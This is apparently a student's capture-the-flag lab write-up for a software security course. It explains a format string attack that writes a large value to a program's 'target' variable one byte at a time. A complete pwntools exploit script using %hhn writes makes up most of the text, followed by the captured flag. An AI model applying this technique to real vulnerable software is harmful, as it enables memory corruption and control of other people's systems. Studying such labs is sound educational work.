# Write Big Numbers

# Context

On this one the goal was to write a big number, looking to the server code, the number was around ~ 3.7 billions.

## How did I got the flag

The same connection and base scrpit, the difference here was that I wouldn't be able to write that many characteres, so the solution was to write a payload with four positions of the target, in wich I had 1 byte in each position, at the end I would have all the four bytes needed to the flag.

```python
from pwn import *

SERVER = "challenges.pedroadao.org"
PORT = 25196

s = remote(SERVER, PORT, timeout=9999) # Estabilish the connection.

elf = ELF("/home/gustavo17/Documents/Segurança de Software (VSDD)/LAB 7/06_write_big_number")
target_address = elf.symbols['target']

# Uso o p32() para inverter o endereço.
msg  = p32(target_address + 0) + p32(target_address + 1) + p32(target_address + 2) + p32(target_address + 3)   # 16 bytes → posições 7,8,9,10

msg += b'%157x' + b'%9$hhn'   # pad 157 → escreve 173 na posição 9
msg += b'%17x' + b'%8$hhn'   # pad 17  → escreve 190 na posição 8
msg += b'%32x' + b'%10$hhn'  # pad 32  → escreve 222 na posição 10
msg += b'%17x' + b'%7$hhn'   # pad 17  → escreve 239 na posição 7

s.sendline(msg)
resposta = s.recvall()

print(resposta)
```

## Flag 

SSof{and_write_Very_BIIIIIG_Numbers}